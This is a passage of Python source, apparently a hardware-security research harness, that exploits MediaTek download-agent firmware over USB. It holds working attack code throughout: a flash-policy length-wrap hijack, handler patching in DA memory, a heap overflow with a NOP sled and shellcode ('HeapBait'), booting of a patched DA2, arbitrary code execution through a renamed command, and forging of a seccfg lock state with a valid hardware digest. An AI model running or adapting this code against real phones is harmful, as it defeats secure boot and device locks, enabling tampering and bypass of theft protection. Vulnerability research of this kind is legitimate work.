                return True
            if "CMD:END" in sv:
                xml.ack()
                _msg("[l1] round2[fix]: acked CMD:END")
            else:
                _msg("[l1] round2[fix]: frame logged only (no ack)")
        _msg("[l1] round2[fix]: fast path done (no CMD:START seen)")
        return True

    items = (["frame"] * 2 + ["ok"] + ["frame", "ok"] * 12)
    step = 0
    idle = 0
    for i in range(80):
        st, v = _bval(xml.get_response, 2.0)
        if st == "ok":
            sv = str(v)
            _msg(f"[l1] round2[fix] read {i}: {sv[:200]!r}")
            idle = 0
            if "CMD:START" in sv:
                xml.ack()
                _msg("[l1] round2[fix]: acked CMD:START -> done")
                return True
            if "CMD:END" in sv:
                xml.ack()
                _msg("[l1] round2[fix]: acked CMD:END")
            else:
                _msg("[l1] round2[fix]: frame logged only (no ack)")
            continue
        idle += 1
        if step >= len(items):
            _msg(f"[l1] round2[fix]: script exhausted after {idle} idle reads")
            break
        it = items[step]
        step += 1
        if it == "ok":
            xml.ack()
            _msg(f"[l1] round2[fix]: idle {idle} -> sent OK reply (#{step})")
        else:
            send_frame()
            _msg(f"[l1] round2[fix]: idle {idle} -> sent handler frame (#{step})")
    return False


def _field(text, name):
    m = re.search(r"<%s>([^<]*)</%s>" % (name, name), text or "")
    return m.group(1) if m else ""


def _da1boot_exchange(xml, args):
    """Hash-slot route: after the round-3 series (slot words + the da1boot
    stub), send a CMD:BOOT-TO xml under the DA2's registered CMD:SET-HOST-INFO
    name and serve the DA1 read engine's CMD:DOWNLOAD-FILE exchange with the
    patched DA2 (--da2-file, DA2 part at file 0x69814, 0x65314 B).  The DA1
    cmd_boot_to (0x201244) then hashes it, compares with the rewritten slot
    0x269628, sets the 2nd-DA state, and the stub jumps to 0x40000000 with
    r0 = 0x2dd768 (kmain checks the 0xfe4a4d42 magic there)."""
    # the round-3 series leaves the cpy3 re-frame hook armed (it expects the old
    # 4 B length xsend first and swallows any 12 B header whose length is 4,
    # e.g. a probe frame): turn it off for this exchange
    CPY3_STATE.update({"arm": False, "stage": 0})
    path = os.path.join(ROOT, getattr(args, "da2_file", "brom_da_test/DA_BR_custom.bin"))
    d = open(path, "rb").read()
    data = d[DA2_START:DA2_START + DA2_LEN]
    assert len(data) == DA2_LEN, len(data)
    _msg(f"[l1] da1boot: DA2 {os.path.basename(path)} {len(data)} B "
         f"sha256 {hashlib.sha256(data).hexdigest()}")
    # source_file address in the DA's own memory (the DA1 cmd_boot_to reads
    # "MEM://<addr>:<len>" and downloads the file there): the cmd_boot_to default
    # 0x7fe83c09a04c is a host pointer, not DA RAM -> L1_BOOT_MEM (default 0x8000000,
    # the same address the harness memaddr rewrite uses)
    mem_off = int(os.environ.get("L1_BOOT_MEM", "0x8000000"), 0)
    xmlcmd = xml.cmd.cmd_boot_to(at_addr=0x40000000, jmp_addr=0x40000000,
                                 host_offset=mem_off, length=len(data))
    xmlcmd = xmlcmd.replace(">CMD:BOOT-TO<", ">CMD:SET-HOST-INFO<")
    if os.environ.get("L1_DA1BOOT_INFO"):
        # 3dg: the handler that answers this command failed a node lookup
        # ("Required XML node path not found") -> add the stock SET-HOST-INFO
        # <info> node, to see whether that stock handler is the one that runs.
        xmlcmd = xmlcmd.replace("</arg>", "<info>1</info></arg>")
    if os.environ.get("L1_DA1BOOT_MIN"):
        # 3dm control: the round-2 SET-HOST-INFO shape, <arg><info>1</info></arg>
        # only (no at_address / jmp_address / source_file).
        xmlcmd = re.sub(r"<arg>.*</arg>", "<arg><info>1</info></arg>", xmlcmd)
    if not xml.xsend(data=xmlcmd):
        _msg("[l1] da1boot: xml send failed")
        return False
    _msg(f"[l1] da1boot: sent BOOT-TO xml as CMD:SET-HOST-INFO ({len(xmlcmd)} B)")
    st, r = _bval(xml.get_response, 10.0)
    _msg(f"[l1] da1boot: ack {st} {r!r}")
    if st != "ok" or r != "OK":
        return False
    if os.environ.get("L1_DA1BOOT_PUSH"):
        # the DA1 cmd_boot_to may issue its first reply read (via the DA2 read
        # callback) before / without its 0xfb request frame reaching the host:
        # answer it with a text OK right away
        xml.ack()
        _msg("[l1] da1boot: push -> sent a text OK reply right after the ack")
    if os.environ.get("L1_DA1BOOT_PROBE"):
        # diagnostic: the probe stub reads one frame via [ctx] read_packet
        # (dst 0x68000000, cap 0xFFFF): answer it now
        xml.xsend(data=b"ZZZZ")
        _msg("[l1] da1boot: probe -> sent one 4 B frame for the stub's read")
    req = ""
    for i in range(8):
        st, v = _bval(xml.get_response, 10.0)
        req = str(v) if st == "ok" else ""
        _msg(f"[l1] da1boot: request {i} {st} {req[:200]!r}")
        if "CMD:DOWNLOAD-FILE" in req:
            break
        if "CMD:END" in req:
            # diagnostic stub returned without the DA1 read exchange
            xml.ack()
            _msg("[l1] da1boot: CMD:END instead of DOWNLOAD-FILE (stub returned early)")
            return True
    if "CMD:DOWNLOAD-FILE" not in req:
        return False
    src = _field(req, "source_file")
    pla = int(_field(req, "packet_length") or "0x1000", 16)
    try:
        length = int(src.split(":")[2], 16)
    except Exception:  # noqa: BLE001
        length = len(data)
    _msg(f"[l1] da1boot: source_file {src!r} length {hex(length)} packet {hex(pla)}")
    xml.ack()
    xml.ack_value(length)
    st, r = _bval(xml.get_response, 10.0)
    _msg(f"[l1] da1boot: OK@{hex(length)} -> {st} {r!r}")
    if st != "ok" or "OK" not in str(r):
        return False
    pos = 0
    n = 0
    while pos < len(data):
        xml.ack_value(0)
        st, r = _bval(xml.get_response, 10.0)
        if st != "ok" or "OK" not in str(r):
            _msg(f"[l1] da1boot: chunk {n} pre-ack -> {st} {r!r}")
            return False
        chunk = data[pos:pos + pla]
        xml.xsend(data=chunk)
        st, r = _bval(xml.get_response, 10.0)
        if st != "ok" or "OK" not in str(r):
            _msg(f"[l1] da1boot: chunk {n} -> {st} {r!r}")
            return False
        pos += len(chunk)
        n += 1
    _msg(f"[l1] da1boot: sent {pos} B in {n} chunks; waiting for the DA1 result / new DA2")
    for i in range(10):
        st, v = _bval(xml.get_response, 20.0)
        sv = str(v)
        _msg(f"[l1] da1boot: frame {i} {st} {sv[:220]!r}")
        if st != "ok":
            continue
        if "CMD:PROGRESS-REPORT" in sv or "CMD:END" in sv:
            xml.ack()
            continue
        if "OK!EOT" in sv:
            xml.ack()
            continue
        if "CMD:START" in sv:
            xml.ack()
            _msg("[l1] da1boot: fresh DA2 sent CMD:START -> booted")
            cust = os.environ.get("L1_CUSTOM")
            if cust:
                _custom_step(xml, cust)
            return True
        xml.ack()
    return False


def _custom_step(xml, path):
    """After the fresh custom DA2 booted: first do the SLA upload (CMD:
    SECURITY-SET-FLASH-POLICY, 0x100 B of zeros; the custom DA2's SLA verify
    stub 0x40008c54 returns 0) so the 23 post-SLA commands get registered —
    among them CMD:SET-HOST-INFO, renamed CMD:CUSTOM.  Then send CMD:CUSTOM:
    handler 0x400023c0 reads 4 B size -> 0x6800F000, size B -> 0x68000000,
    blx 0x68000000."""
    try:
        if not os.path.isabs(path):
            path = os.path.join(ROOT, path)
        data = open(path, "rb").read()
    except OSError as e:
        _msg(f"[l1] custom: cannot read {path}: {e}")
        return False
    # 1. SLA upload (registers the post-SLA commands incl. CMD:CUSTOM)
    sla = b"\x00" * 0x100
    res = xml.send_command(xml.cmd.cmd_security_set_flash_policy(host_offset=0x8000000, length=len(sla)))
    _msg(f"[l1] custom: sla cmd -> {type(res).__name__}")
    if type(res).__name__ != "DwnFile":
        return False
    xml.ack_value(len(sla))
    r = xml.get_response()
    _msg(f"[l1] custom: sla OK@{hex(len(sla))} -> {r!r}")
    if "OK" not in str(r):
        return False
    xml.ack_value(0)
    r = xml.get_response()
    _msg(f"[l1] custom: sla pre-ack -> {r!r}")
    if "OK" not in str(r):
        return False
    xml.xsend(data=sla)
    r = xml.get_response()
    _msg(f"[l1] custom: sla chunk -> {r!r}")
    if "OK" not in str(r):
        return False
    ok_sla = False
    for i in range(6):
        st, v = _bval(xml.get_response, 10.0)
        sv = str(v) if st == "ok" else ""
        _msg(f"[l1] custom: sla frame {i} {st} {sv[:160]!r}")
        if st != "ok":
            continue
        if "CMD:START" in sv:
            xml.ack()
            ok_sla = True
            break
        xml.ack()
    if not ok_sla:
        _msg("[l1] custom: sla exchange failed")
        return False
    # 2. CMD:CUSTOM with the payload
    cmd = ('<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
           '<command>CMD:CUSTOM</command></da>')
    _msg(f"[l1] custom: CMD:CUSTOM payload {len(data)} B {os.path.basename(path)}")
    if not xml.xsend(data=cmd):
        return False
    st, r = _bval(xml.get_response, 10.0)
    _msg(f"[l1] custom: ack {st} {r!r}")
    if st != "ok" or r != "OK":
        return False
    xml.xsend(data=len(data).to_bytes(4, "little"))
    xml.xsend(data=data)
    ok = False
    for i in range(8):
        st, v = _bval(xml.get_response, 10.0)
        sv = str(v) if st == "ok" else ""
        _msg(f"[l1] custom: frame {i} {st} {sv[:200]!r}")
        if st != "ok":
            continue
        if "CMD:START" in sv:
            xml.ack()
            _msg("[l1] custom: done")
            ok = True
            break
        xml.ack()
    return ok


def _thumb_prep_desc(phase, lo):
    """Thumb code for da_xml.bin's UFS command descriptor prep (0x2ce4/0x2d34)
    rewritten to the layout our DA's ufshcd_queuecommand (0x40022aec) expects
    (LK's ufs_rpmb_read descriptor): [0]=0xc4, [1]=tag, [4]=phase,
    [9..10]=0xecb5/0xeca2, [0xb]=0, [0xc]=1, [0x10]=0x200, [0x1a]=0xc,
    [0x1c]=0x200, [0x20]=frame ptr (desc+0x28).  r0 = desc, r1 = tag."""
    def w(x):
        return struct.pack("<H", x & 0xFFFF)

    b = bytearray()
    b += w(0xB510)              # push {r4, lr}
    b += w(0x4604)              # mov r4, r0
    b += w(0x2200)              # movs r2, #0
    for off in range(0, 36, 4):
        b += w(0x6000 | ((off // 4) << 6) | (4 << 3) | 2)   # str r2, [r4, #off]
    b += w(0x22C4)              # movs r2, #0xc4
    b += w(0x7022)              # strb r2, [r4, #0]
    b += w(0x7061)              # strb r1, [r4, #1]
    b += w(0x2200 | phase)      # movs r2, #phase
    b += w(0x6062)              # str r2, [r4, #4]
    b += w(0x2200 | lo)         # movs r2, #lo
    b += w(0x7262)              # strb r2, [r4, #9]
    b += w(0x22EC)              # movs r2, #0xec
    b += w(0x72A2)              # strb r2, [r4, #10]
    b += w(0x2201)              # movs r2, #1
    b += w(0x60E2)              # str r2, [r4, #12]
    b += w(0xF240) + w(0x2200)  # movw r2, #0x200
    b += w(0x6122)              # str r2, [r4, #16]
    b += w(0x220C)              # movs r2, #0xc
    b += w(0x76A2)              # strb r2, [r4, #26]
    b += w(0xF240) + w(0x2200)  # movw r2, #0x200
    b += w(0x61E2)              # str r2, [r4, #28]
    b += w(0xF104) + w(0x0328)  # add.w r3, r4, #0x28
    b += w(0x6223)              # str r3, [r4, #32]
    b += w(0xBD10)              # pop {r4, pc}
    b += w(0xBF00) * ((0x50 - len(b)) // 2)
    assert len(b) == 0x50, len(b)
    return bytes(b)


def _fix_xml_ufs_desc(xdata):
    """Patch da_xml.bin (loaded at 0x68000000) so its UFS RPMB command
    descriptor prep builds the struct our DA's ufshcd_queuecommand wants.
    The stock blob writes a different (shifted) layout: run 3fl's CUSTOMRPMBR
    got UFS result 8 and no data.  Set L1_FIXRPMB=1 to apply."""
    xd = bytearray(xdata)
    if len(xd) < 0x2d84 or bytes(xd[0x2ce4:0x2ce8]) != bytes.fromhex("f0b503af") \
            or bytes(xd[0x2d34:0x2d38]) != bytes.fromhex("f0b503af"):
        _msg(f"[l1] fixrpmb: unexpected blob {len(xd)} B "
             f"{bytes(xd[0x2ce4:0x2ce8]).hex()}/{bytes(xd[0x2d34:0x2d38]).hex()}")
        return xdata
    p1 = _thumb_prep_desc(1, 0xB5)   # 0xecb5 (read phase)
    p2 = _thumb_prep_desc(2, 0xA2)   # 0xeca2 (response phase)
    xd[0x2ce4:0x2d34] = p1
    xd[0x2d34:0x2d84] = p2
    _msg("[l1] fixrpmb: da_xml prep1/prep2 rewritten to the DA ufshcd_queuecommand layout")
    return bytes(xd)


def _probe_rpmb_read(ext, sector, sectors):
    """CUSTOMRPMBR like v6.custom_rpmb_read, but always drains CMD:END/START
    (the stock helper returns early on error and leaves the stream desynced)."""
    xml = ext.xflash
    res = {"ack": None, "data": b"", "err": None, "end": None, "start": None}
    try:
        if not ext.xsend(xml.cmd.create_cmd("CUSTOMRPMBR")):
            res["err"] = "xsend failed"
            return res
        r = xml.get_response()
        res["ack"] = str(r)[:60]
        if r != "OK":
            res["err"] = f"ack {r!r}"
            return res
        ext.xsend(int(sector))
        ext.xsend(int(sectors))
        data = bytearray()
        for i in range(int(sectors)):
            tmp = xml.get_response(raw=True)
            if not isinstance(tmp, (bytes, bytearray)) or len(tmp) != 0x100:
                res["err"] = (f"blk {i}: "
                              f"{bytes(tmp).hex() if isinstance(tmp, (bytes, bytearray)) else tmp!r}")
                break
            data.extend(tmp)
        res["data"] = bytes(data)
        end = xml.get_response()
        res["end"] = str(end)[:90]
        xml.ack()
        start = xml.get_response()
        res["start"] = str(start)[:90]
        xml.ack()
    except Exception as e:  # noqa: BLE001
        res["err"] = f"{type(e).__name__}: {e}"
    return res


def _probe_run(ext):
    """Read-only probe after the DA XML extension is loaded (L1_PROBE=1).

    Reads only: DA memory (CUSTOMMEMR), seccfg (readflash), the DA's HACC RPMB
    key derivation (CUSTOMRPMBI), the RPMB tail (CUSTOMRPMBR) and the SEJ HACC
    transform (CUSTOMREGR/W) to check the stored seccfg digest."""
    import hashlib
    import json
    xml = ext.xflash
    out_dir = os.path.join(ROOT, "brom_da_test", "readouts")
    os.makedirs(out_dir, exist_ok=True)
    rep = {}
    _msg("[l1] probe: start")

    # 1) DA memory reads (CUSTOMMEMR): UFS desc scratch, ext storage flag, meid
    try:
        for addr, ln, tag in ((0x4006a700, 0x40, "desc_scratch"),
                              (0x6800410c, 0x10, "ext_storage_flag"),
                              (0x1008ec, 0x10, "meid_reg")):
            raw = ext.custom_read(addr, ln)
            hexs = bytes(raw).hex() if raw else None
            _msg(f"[l1] probe: mem {tag} {hex(addr)} -> {hexs if hexs else raw!r}")
            rep[f"mem_{tag}"] = hexs
            if tag == "desc_scratch" and raw:
                with open(os.path.join(out_dir, "da_desc_scratch.bin"), "wb") as f:
                    f.write(bytes(raw))
    except (Exception, SystemExit) as e:  # noqa: BLE001
        _msg(f"[l1] probe: mem reads failed {type(e).__name__}: {e}")

    # 1b) devinfo / efuse window (SBC anchor: word 0x1f @0x11c10060, words
    #     0x37..0x3E @0x11c10090..0xac, level-1/2 extra words @0x11c10810..)
    try:
        for addr, ln, tag in ((0x11c10000, 0x120, "devinfo0"),
                              (0x11c10800, 0x30, "devinfo1")):
            raw = ext.custom_read(addr, ln)
            if raw and len(raw) >= 4:
                raw = bytes(raw)
                with open(os.path.join(out_dir, f"{tag}_mmio.bin"), "wb") as f:
                    f.write(raw)
                rep[f"{tag}_mmio"] = raw.hex()
                _msg(f"[l1] probe: {tag} mmio {hex(addr)}+{hex(len(raw))} -> {raw.hex()}")
                if tag == "devinfo0" and len(raw) >= 0xb0:
                    v1f = int.from_bytes(raw[0x60:0x64], "little")
                    sbc = (v1f & 3) >> 1
                    h = b"".join(raw[0x90 + i:0x94 + i] for i in range(0, 32, 4))
                    _msg(f"[l1] probe: devinfo word1f={v1f:#x} sbc_en={sbc} "
                         f"root_hash={h.hex()}")
                elif tag == "devinfo1" and len(raw) >= 0x20:
                    _msg(f"[l1] probe: devinfo 0x10810 {raw[0x10:0x20].hex()}")
            else:
                _msg(f"[l1] probe: {tag} mmio {hex(addr)} -> {raw!r}")
    except (Exception, SystemExit) as e:  # noqa: BLE001
        _msg(f"[l1] probe: devinfo mmio failed {type(e).__name__}: {e}")

    # 2) seccfg partition (readflash)
    sec_data = b""
    try:
        addr = None
        _, gpt = xml.partition.get_gpt(ext.mtk.config.gpt_settings, "user")
        if gpt is not None:
            for pe in gpt.partentries:
                if pe.name == "seccfg":
                    addr = pe.sector * gpt.sectorsize
                    break
        _msg(f"[l1] probe: seccfg addr {hex(addr) if addr is not None else None}")
        if addr is not None:
            d = xml.readflash(addr=addr, length=0x1000, filename="", parttype="user",
                              display=False)
            if isinstance(d, (bytes, bytearray)) and len(d) >= 0x3c:
                sec_data = bytes(d)
                with open(os.path.join(out_dir, "seccfg_probe.bin"), "wb") as f:
                    f.write(sec_data)
                magic, ver, size, lock, dmv, sbr = struct.unpack_from("<6I", sec_data, 0)
                endflag = struct.unpack_from("<I", sec_data, 0x18)[0]
                _msg(f"[l1] probe: seccfg {len(sec_data)} B magic={magic:#x} ver={ver} "
                     f"size={size:#x} lock={lock} dmv={dmv} sbr={sbr} end={endflag:#x} "
                     f"digest={sec_data[0x1c:0x3c].hex()}")
                rep["seccfg"] = {"len": len(sec_data), "magic": hex(magic), "ver": ver,
                                 "size": size, "lock": lock, "end": hex(endflag),
                                 "digest": sec_data[0x1c:0x3c].hex()}
            else:
                _msg(f"[l1] probe: seccfg read returned {type(d).__name__} "
                     f"{len(d) if d else d!r}")
    except (Exception, SystemExit) as e:  # noqa: BLE001
        _msg(f"[l1] probe: seccfg failed {type(e).__name__}: {e}")

    # 3) DA-derived RPMB key (CUSTOMRPMBI, no CUSTOMRPMBK: meid forced to zeros)
    cfg = ext.mtk.config
    saved_meid = cfg.meid
    try:
        _msg(f"[l1] probe: config.meid {saved_meid.hex() if saved_meid else saved_meid!r}")
        cfg.meid = b"\x00" * 16
        ok = ext.custom_rpmb_init()
        _msg(f"[l1] probe: custom_rpmb_init -> {ok}")
    except (Exception, SystemExit) as e:  # noqa: BLE001
        _msg(f"[l1] probe: rpmb key failed {type(e).__name__}: {e}")
    finally:
        cfg.meid = saved_meid

    # 4) RPMB tail 0xffe0..0xffff (LK log: base_offset : 0xffe0 = rpmb_size
    #    0x1000000; record = block+0 magic "Jz8PNRUF", block+1 sig_len, block+2+ sig)
    try:
        chunks = bytearray()
        for sec in (0xffe0, 0xfff0):
            r = _probe_rpmb_read(ext, sec, 0x10)
            _msg(f"[l1] probe: rpmb {hex(sec)}+16 -> {len(r['data'])} B err={r['err']!r} "
                 f"end={r['end']!r} start={r['start']!r}")
            rep.setdefault("rpmb_steps", []).append(
                {k: r[k] for k in ("ack", "err", "end", "start")} | {"len": len(r["data"])})
            if len(r["data"]) != 0x100 * 0x10:
                break
            chunks.extend(r["data"])
        if chunks:
            with open(os.path.join(out_dir, "rpmb_tail.bin"), "wb") as f:
                f.write(bytes(chunks))
            rep["rpmb_tail_len"] = len(chunks)
            rep["rpmb_head32"] = bytes(chunks[:32]).hex()
            _msg(f"[l1] probe: rpmb_tail {len(chunks)} B head {bytes(chunks[:32]).hex()}")
            for i in (0, 1, 2):
                blk = bytes(chunks[i * 256:(i + 1) * 256])
                _msg(f"[l1] probe: rpmb blk+{i} {blk[:48].hex()}")
    except (Exception, SystemExit) as e:  # noqa: BLE001
        _msg(f"[l1] probe: rpmb step failed {type(e).__name__}: {e}")

    # 5) seccfg digest check via the DA's SEJ block (CUSTOMREGR/W, read-only)
    if sec_data:
        try:
            hwc = ext.cryptosetup()
            sej = hwc.sej
            plain = hashlib.sha256(sec_data[:0x1c]).digest()
            stored = sec_data[0x1c:0x3c]
            _msg(f"[l1] probe: sha256(hdr) {plain.hex()}")
            res = {}
            for name, fn in (
                ("hw_noxor_enc", lambda: sej.sej_sec_cfg_hw(plain, encrypt=True, noxor=True)),
                ("hw_noxor_dec", lambda: sej.sej_sec_cfg_hw(stored, encrypt=False, noxor=True)),
                ("hw_xor_enc", lambda: sej.sej_sec_cfg_hw(plain, encrypt=True, noxor=False)),
                ("v3_new_enc", lambda: sej.sej_sec_cfg_hw_V3(plain, encrypt=True, legacy=False)),
                ("v3_leg_enc", lambda: sej.sej_sec_cfg_hw_V3(plain, encrypt=True, legacy=True)),
                ("v3_new_dec", lambda: sej.sej_sec_cfg_hw_V3(stored, encrypt=False, legacy=False)),
                ("v3_leg_dec", lambda: sej.sej_sec_cfg_hw_V3(stored, encrypt=False, legacy=True)),
            ):
                try:
                    v = bytes(fn() or b"")
                except Exception as e:  # noqa: BLE001
                    _msg(f"[l1] probe: sej {name} raised {type(e).__name__}: {e}")
                    continue
                _msg(f"[l1] probe: sej {name} {v.hex()} "
                     f"enc_match={v == stored} dec_match={v == plain}")
                res[name] = {"val": v.hex(), "enc": v == stored, "dec": v == plain}
            rep["sej"] = res
            new_lock = os.environ.get("L1_SEJ_LOCK")
            if new_lock:
                # craft a seccfg copy with another lock_state and a valid SEJ
                # digest (the HACC transform only runs on the device)
                lv = int(new_lock, 0)
                hdr = bytearray(sec_data[:0x1c])
                struct.pack_into("<I", hdr, 0xc, lv)
                plain2 = hashlib.sha256(bytes(hdr)).digest()
                dig2 = bytes(sej.sej_sec_cfg_hw(plain2, encrypt=True, noxor=True) or b"")
                if len(dig2) == 0x20:
                    img = bytearray(sec_data)
                    img[:0x1c] = hdr
                    img[0x1c:0x3c] = dig2
                    path = os.path.join(out_dir, f"seccfg_lock{lv}.bin")
                    with open(path, "wb") as f:
                        f.write(bytes(img))
                    rep["sej_new"] = {"lock": lv, "sha": plain2.hex(),
                                      "digest": dig2.hex(), "file": path}
                    _msg(f"[l1] probe: sej new lock={lv} sha={plain2.hex()} "
                         f"digest={dig2.hex()} -> {path}")
                else:
                    _msg(f"[l1] probe: sej new lock={lv} digest len {len(dig2)}")
        except (Exception, SystemExit) as e:  # noqa: BLE001
            _msg(f"[l1] probe: sej failed {type(e).__name__}: {e}")

    try:
        with open(os.path.join(out_dir, "probe_report.json"), "w") as f:
            json.dump(rep, f, indent=1)
    except OSError as e:
        _msg(f"[l1] probe: report write failed {e}")
    _msg("[l1] probe: done")


def _hijack_round3(xml, fake_len, payload):
    """Another SET-FLASH-POLICY hijack round on the live dispatcher (after
    round 2 acked CMD:START and got the OK for its loop-top message read)."""
    CPY3_STATE.update({"arm": False, "stage": 0})
    _msg(f"[l1] round3: SET-FLASH-POLICY (wrap), payload {len(payload)} B")
    result = xml.send_command(
        xml.cmd.cmd_security_set_flash_policy(host_offset=0x8000000, length=int(os.environ.get("L1_FP_LEN", "0x100"), 0)))
    if type(result).__name__ != "DwnFile":
        _msg(f"[l1] round3: no DwnFile: {result!r}")
        return False
    xml.ack_value(fake_len)
    resp = xml.get_response()
    _msg(f"[l1] round3: OK@{hex(fake_len)} -> {resp!r}")
    if "OK" not in resp:
        return False
    xml.ack_value(0)
    _msg(f"[l1] round3: chunk pre-ack -> {_bounded(xml.get_response, 5.0)}")
    xml.xsend(data=payload)
    _msg(f"[l1] round3: chunk sent; DA -> {_bounded(xml.get_response, 5.0)}")
    xml.usbwrite(struct.pack("<III", 0xFEEEEEEF, 1, 4))
    xml.usbwrite(b"ZZZZ")
    _msg("[l1] round3: sent ZZZZ text frame")
    ok = False
    acked_err = False
    probed = False
    for i in range(8):
        # mtkclient #460 (2026-12-23): on MT6789/MT8781V a V6 DA can go silent
        # after a CMD:END ack because its next read got out of step (desync),
        # not because it died.  So after an ERR ack wait only 3 s for the next
        # frame; on silence send ONE probe OK frame (the frame the dispatcher's
        # loop-top read expects) and keep reading.
        to = 3.0 if (acked_err and not probed and not os.environ.get("L1_NOPROBE")) else 20.0
        st, v = _bval(xml.get_response, to)
        if st != "ok":
            _msg(f"[l1] round3 read {i}: {st} {v}")
            if acked_err and not probed and not os.environ.get("L1_NOPROBE"):
                probed = True
                xml.ack()
                _msg("[l1] round3: silent after ERR ack -> sent one probe OK frame")
                continue
            break
        sv = str(v)
        _msg(f"[l1] round3 read {i}: {sv[:200]!r}")
        if sv.strip() == "ERR":
            xml.ack()
            acked_err = True
            _msg("[l1] round3: ERR -> acked")
            if os.environ.get("L1_STICKY"):
                # the round-3 stub stays the write callback and swallows the
                # later writes: the dispatcher's loop-top message read is the
                # next host->DA read -> send its OK now, do not wait for
                # CMD:START (it will never be written).
                xml.ack()
                _msg("[l1] round3: sticky -> sent OK for the loop-top read")
                ok = True
                break
            continue
        if "CMD:START" in sv:
            xml.ack()
            _msg("[l1] round3: acked CMD:START -> done")
            ok = True
            break
        if "CMD:END" in sv:
            xml.ack()
            _msg("[l1] round3: acked CMD:END")
            continue
    CPY3_STATE.update({"arm": True, "stage": 0})
    _msg(f"[l1] round3: done ok={ok}; cpy3 re-armed")
    return ok


def _heapbait_stage(xml, args):
    """HeapBait (XML/V6, penumbra heapbait.rs) on the live DA2.
    L1_HEAPBAIT=aio1: benign test of the AIO command path — send
    CMD:SECURITY-SET-ALLINONE-SIGNATURE (source_file name) with a small data
    block through the normal command + upload exchange and expect CMD:END OK.
    (The DA mallocs and reads the host file: AIO1 of the exploit.)"""
    # the round-2/3 series leaves the cpy3 re-frame hook armed (it drops a
    # 4 B length frame and re-frames xdata): turn it off for this exchange
    CPY3_STATE.update({"arm": False, "stage": 0})
    mode = os.environ.get("L1_HEAPBAIT", "aio1")
    if mode == "aio1":
        data = bytes(range(256)) * 4
        fname = os.environ.get("L1_HB_NAME", "aio1")
        cmd = xml.cmd.cmd_security_set_allinone_signature(
            host_offset=0x8000000, length=len(data), filename=fname)
        _msg(f"[l1] hb: AIO1 cmd {len(cmd)} B, data {len(data)} B, name {fname!r}")
        result = xml.send_command(cmd)
        _msg(f"[l1] hb: AIO1 -> {type(result).__name__}")
        if type(result).__name__ != "DwnFile":
            _msg(f"[l1] hb: AIO1 result {result!r}")
            return False
        _msg(f"[l1] hb: DwnFile source_file={getattr(result, 'source_file', None)!r} "
             f"packet_length={getattr(result, 'packet_length', None)!r}")
        ok = xml.upload(result, data)
        _msg(f"[l1] hb: upload -> {ok}")
        return bool(ok)
    if mode == "hb":
        # full HeapBait: AIO1 (NOP sled + shellcode), AIO2 (5000-char
        # source_file), overflow (OK@0x13fc, 0x140C-byte chunk: the fake
        # alloc header ptr=0x400673e4 / size=sled addr), GETBAITED, CMD:END.
        sled_nops = int(os.environ.get("L1_HB_SLED", "0x5000000"), 0)
        sled_addr = int(os.environ.get("L1_HB_ADDR", "0x44875400"), 0)
        pfile = os.environ.get("L1_HB_PAYLOAD", "brom_da_test/hb_payload.bin")
        if not os.path.isabs(pfile):
            pfile = os.path.join(ROOT, pfile)
        sc = open(pfile, "rb").read()
        nob = struct.pack("<I", 0xE320F000)
        data = nob * (sled_nops // 4) + sc
        _msg(f"[l1] hb: AIO1 sled {hex(sled_nops)} + payload {len(sc)} = {len(data)} B")
        cmd1 = xml.cmd.cmd_security_set_allinone_signature(
            host_offset=0x8000000, length=len(data), filename="hb1")
        r1 = xml.send_command(cmd1)
        if type(r1).__name__ != "DwnFile":
            _msg(f"[l1] hb: AIO1 not DwnFile: {type(r1).__name__}")
            return False
        ok = xml.upload(r1, data)
        _msg(f"[l1] hb: AIO1 upload -> {ok}")
        if not ok:
            return False
        cmd2 = xml.cmd.cmd_security_set_allinone_signature(
            host_offset=0x8000000, length=0x13FC, filename="A" * 5000)
        r2 = xml.send_command(cmd2)
        if type(r2).__name__ != "DwnFile":
            _msg(f"[l1] hb: AIO2 not DwnFile: {type(r2).__name__}")
            return False
        _msg(f"[l1] hb: AIO2 DwnFile packet_length={getattr(r2, 'packet_length', None)!r} "
             f"source_file len {len(str(getattr(r2, 'source_file', '')))}")
        xml.ack_value(0x13FC)
        st, v = _bval(xml.get_response, 10.0)
        _msg(f"[l1] hb: OK@0x13fc -> {st} {str(v)[:80]!r}")
        xml.ack_value(0)
        st, v = _bval(xml.get_response, 10.0)
        _msg(f"[l1] hb: OK@0x0 -> {st} {str(v)[:80]!r}")
        fake = bytearray(0x1400)
        fake += struct.pack("<III", 0x54494142, 0x400673E4, sled_addr)
        xml.xsend(data=bytes(fake))
        st, v = _bval(xml.get_response, 10.0)
        _msg(f"[l1] hb: overflow {len(fake)} B sent -> {st} {str(v)[:80]!r}")
        xml.xsend(data=b"GETBAITED\0")
        st, v = _bval(xml.get_response, 10.0)
        _msg(f"[l1] hb: GETBAITED -> {st} {str(v)[:80]!r}")
        for i in range(6):
            st, v = _bval(xml.get_response, 10.0)
            sv = str(v)
            _msg(f"[l1] hb: end {i} {st} {sv[:150]!r}")
            if st != "ok":
                break
            xml.ack()
            if "CMD:START" in sv:
                break
        return True
    _msg(f"[l1] hb: unknown mode {mode!r}")
    return False


def round2_handler_patch(xml, payload, handler_code, fake_len, args):
    """2nd SET-FLASH-POLICY length-wrap round after the register stub.
    The patch stub reads <handler_code> from the host into 0x400023c8 (the
    CMD:SET-HOST-INFO handler body), repairs the free list, restores the
    write callback and returns to the real write (CMD:END)."""
    _msg(f"[l1] round2: SET-FLASH-POLICY (wrap), chunk {len(payload)} B, "
         f"handler {len(handler_code)} B")
    if os.environ.get("L1_CTRL_TEST"):
        # control-char probe: does the DA's XML parser accept bytes 0x01..0x0F
        # in the <info> hostinfo string?  (needed to drop the 0x440 bias sub in
        # the 13-word decoder)
        ctrl = bytes(range(1, 16)) + b"AB"
        xm = (b'<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
              b'<command>CMD:SET-HOST-INFO</command><arg><info>' + ctrl +
              b'</info></arg></da>')
        try:
            ct = xml.send_command(xm + b"\x00")
        except Exception as e:  # noqa: BLE001
            ct = f"EXC {type(e).__name__}: {e}"
        _msg(f"[l1] ctrl-test: SET-HOST-INFO with 0x01..0x0F ({len(ctrl)} B) -> {ct!r}")
    if "patchcpy7" in getattr(args, "handler_file", "") and not os.environ.get("L1_ROUND3_FILE"):
        # raw NUL-free 56 B body (the XML <info> value is a C string): the
        # patchcpy7 stub memcpy's it from the hostinfo buffer to 0x400023c8
        body = open(os.path.join(ROOT, "brom_da_test/handler_x_nulfree.bin"), "rb").read()
        xm = (b'<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
              b'<command>CMD:SET-HOST-INFO</command><arg><info>' + body +
